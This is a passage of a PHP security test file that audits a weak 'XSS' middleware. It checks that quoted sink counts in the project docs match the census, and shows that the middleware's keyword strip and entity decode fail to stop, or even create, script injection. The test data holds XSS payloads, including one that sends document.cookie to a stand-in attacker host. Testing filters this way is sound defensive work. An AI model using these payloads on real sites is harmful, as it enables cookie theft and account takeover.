     * gap register's row, the owner decision package and the census report. **A duplicated figure
     * is only safe if something checks it** -- CLAUDE.md §4 records eleven docblocks carrying a
     * stale model-caching figure that nothing asserted, and this very figure was already stale once
     * here: `XssStripMutatesMerchantProseTest` said 155 for an hour after four sinks closed.
     *
     * Keyed on the PHRASE and not on a line, and it reads the number that precedes the phrase, so
     * rewording the sentence around it is free and changing the number is not.
     */
    public function test_every_document_that_quotes_the_figure_quotes_the_measured_one(): void
    {
        $measured = 0;

        foreach (self::INVENTORY as $code) {
            if (self::DISPOSITIONS[$code][1]) {
                $measured++;
            }
        }

        $quoting = [
            'tests/Feature/Security/XssStripMutatesMerchantProseTest.php',
            'docs/development/MASTER-PLAN-GAP-REGISTER.md',
            'docs/development/OWNER-DECISION-PACKAGE.md',
            'docs/security/J43-OUTPUT-ESCAPING-CENSUS.md',
        ];

        foreach ($quoting as $path) {
            $text = (string) file_get_contents($this->root() . '/' . $path);

            $found = preg_match_all(
                '/(\d+)\D{0,24}?render(?:s|ing)? typed input without escaping/i',
                str_replace(['**', '`'], '', $text),
                $m
            );

            $this->assertGreaterThan(0, $found,
                "{$path} no longer states the figure in the phrase this reads -- \"<n> ... render "
                . 'typed input without escaping\". Either restore the phrase or remove this path '
                . 'from the list, but do not leave an unchecked copy of the number behind.');

            /*
             * AND EVERY OCCURRENCE OF THE PHRASE CARRIES A NUMBER THIS READ. The pattern above
             * allows at most 24 non-digit characters between the two, so a sentence that puts the
             * figure further from the phrase would be skipped silently -- which is the shape of
             * every census that stops looking at part of its subject and reports a clean result.
             */
            $this->assertSame(
                preg_match_all('/render(?:s|ing)? typed input without escaping/i', $text),
                $found,
                "{$path} states the phrase more often than it states a number next to it, so one "
                . 'copy of the figure is not being checked. Put the number within a couple of '
                . 'words of the phrase.'
            );

            foreach ($m[1] as $quoted) {
                $this->assertSame($measured, (int) $quoted,
                    "{$path} says {$quoted} surfaces render typed input without escaping it; the "
                    . "census measures {$measured}. Whichever is right, they have to agree -- this "
                    . 'is the figure the J43 decision turns on.');
            }
        }
    }

    /**
     * And the premise of the whole exercise: the strip is NOT what protects those surfaces.
     *
     * `XSS::STRIPPED_SUBSTRINGS` deletes the literal lowercase words `javascript` and `alert`
     * (its two entity needles are dead code -- a decode runs first). So at any site above, a
     * payload spelled without those two words reaches the page today, unchanged. The strip changes
     * an attacker's spelling, not their capability -- which is why its removal is a data decision
     * rather than a security regression, and why these sites are findings in their own right.
     */
    public function test_the_strip_blocks_none_of_the_payloads_those_surfaces_would_render(): void
    {
        $payloads = [
            '<img src=x onerror=confirm(1)>',
            '<svg onload=print()>',
            '<a href="JavaScript:confirm(1)">x</a>',
            '<script>fetch("//evil.example?c="+document.cookie)</script>',
            '<img src=x onerror=Alert(1)>',
        ];

        foreach ($payloads as $payload) {
            $this->assertSame(
                $payload,
                $this->asTheMiddlewareRewritesIt($payload),
                'the strip now alters this payload, so the claim that it blocks nothing at the '
                . 'unescaped sinks needs re-measuring'
            );
        }
    }

    /**
     * AND ON ONE SHAPE IT IS WORSE THAN NOTHING: an ALREADY-ESCAPED payload comes out live.
     *
     * `handle()` runs `htmlspecialchars_decode()` BEFORE the strip, so a value that was safe text
     * on the way in is stored as markup. At any `R`, `C`, `M` or `X` site above, that is the
     * middleware named `XSS` manufacturing the injection rather than preventing one. It is the
     * question GAP-370's amendment adds -- whether the decode belongs there at all -- and it is
     * measured here so the answer is not an argument.
     */
    public function test_the_decode_turns_escaped_text_into_live_markup(): void
    {
        $this->assertSame(
            '<iframe srcdoc="<script>confirm(1)</script>">',
            $this->asTheMiddlewareRewritesIt('&lt;iframe srcdoc="&lt;script&gt;confirm(1)&lt;/script&gt;"&gt;'),
            'the middleware no longer decodes entities before storing, so this amplification is '
            . 'closed and GAP-370\'s second question is answered'
        );

        $this->assertSame(
            '<script>(1)</script>',
            $this->asTheMiddlewareRewritesIt('&lt;script&gt;alert(1)&lt;/script&gt;'),
            'the measured value in GAP-370 has changed: an escaped script block came in and a '
            . 'live one with the word `alert` deleted came out'
        );
    }

    /**
     * The sweep exactly as `XSS::handle()` applies it, through the real constant.
     *
     * Not a copy of the four substrings: `XssInputSanitizerProposalTest` records why the list is a
     * constant -- a test that re-declares the thing it measures keeps passing after the thing
     * changes.
     */
    private function asTheMiddlewareRewritesIt(string $value): string
    {
        return str_replace(
            \App\Http\Middleware\XSS::STRIPPED_SUBSTRINGS,
            '',
            htmlspecialchars_decode($value)
        );
    }
}
